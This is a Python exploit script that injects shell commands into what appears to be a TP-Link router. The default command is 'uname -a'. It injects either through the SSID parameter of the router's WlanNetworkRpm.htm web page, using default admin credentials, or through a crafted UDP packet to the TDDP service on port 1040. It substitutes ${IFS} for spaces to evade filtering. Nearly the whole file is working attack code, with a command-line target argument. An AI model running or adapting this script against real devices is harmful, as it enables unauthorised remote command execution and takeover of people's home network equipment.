import argparse
import base64
import socket
import struct
import sys
import urllib.parse
import urllib.request

p = argparse.ArgumentParser()
p.add_argument("target")
p.add_argument("-port", type=int, default=80)
p.add_argument("-user", default="admin")
p.add_argument("-pass", dest="pw", default="admin")
p.add_argument("-cmd", default="uname -a")
p.add_argument("-tddp", action="store_true")
a = p.parse_args()

ip = a.target
cmd = a.cmd or "uname -a ; id "
cmd = cmd.replace(" ", "${IFS}")
print("+ sending payload")
def p(x, num):
    return struct.pack_into("<I", x, num, 1)

if a.tddp:
    buf = bytearray(380)
    p(buf, 4)
    p(buf, 12)
    ssid = f";{cmd};".encode()[:32]
    buf[28:28+len(ssid)] = ssid

    pkt = struct.pack("!BBH I", 0x01, 0x02, 0xFFC4, len(buf)) + bytes(buf)

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(5)
    s.sendto(pkt, (ip, 1040))
    print(len(pkt))
    print(f"+ tddp pkt sent @ {ssid}")
    try:
        r, _ = s.recvfrom(4096)
        # print(f"+ resp: {r}")
        print(f"+ resp: {r.hex()}")
    except socket.timeout:
        print("+ bro wtf")
    s.close()
else:
    # auth path
    auth = base64.b64encode(f"{a.user}:{a.pw}".encode()).decode()
    ssid = f";{cmd};#"
    q = urllib.parse.urlencode({"ssid1": ssid, "channel": "6", "mode": "9", "chanWidth": "2", "secType": "0", "Save": "Save"})
    q_orig = urllib.parse.unquote(q)
    url = f"http://{ip}:{a.port}/userRpm/WlanNetworkRpm.htm?{q}"
    print(q_orig)
    req = urllib.request.Request(url)
    req.add_header("Cookie", f"Authorization=Basic {auth}")
    req.add_header("Referer", f"http://{ip}:{a.port}/userRpm/WlanNetworkRpm.htm")

    try:
        r = urllib.request.urlopen(req, timeout=10)
        print(f"+ {r.status}")
    except urllib.error.HTTPError as e:
        print(f"+ {e.code}")
    except socket.timeout:
        print("+ timeout (???) maybe it workd")
    except:
        pass
